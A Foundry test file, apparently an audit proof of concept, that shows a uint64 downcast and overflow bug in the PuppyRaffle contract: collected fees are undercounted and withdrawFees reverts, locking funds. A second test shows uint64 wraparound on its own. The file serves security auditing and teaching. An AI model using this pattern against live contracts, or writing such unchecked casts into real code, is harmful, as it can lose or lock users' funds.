// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract TestDownCastAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 25e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_down_cast_attack() public {
        // Set up raffle with 4 players (100 ETH)
        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
        assertEq(address(puppyRaffle).balance, 100e18);

        // Advance time past raffle duration and select winner
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Totalfees should be 20 ETH (20% of 100 ETH); assert total fees are less than expected
        uint256 totalFees = puppyRaffle.totalFees();
        uint256 expectedFees = (4 * entranceFee * 20) / 100;
        assertLt(totalFees, expectedFees);

        // Withdraw fees and assert that withdraws fail because
        // address(this).balance != uint256(totalFees)
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
    }

    function test_overflow() public {
        // Demonstrate uint64 overflow (max value is 2^64 - 1)
        uint64 currentFees = type(uint64).max;
        uint64 fees = 10;
        uint64 totalFees = currentFees + fees;

        console2.log('totalFees', uint256(totalFees));
        assertLt(uint256(totalFees), uint256(currentFees));
        assertLt(uint256(totalFees), uint256(fees));
    }
}
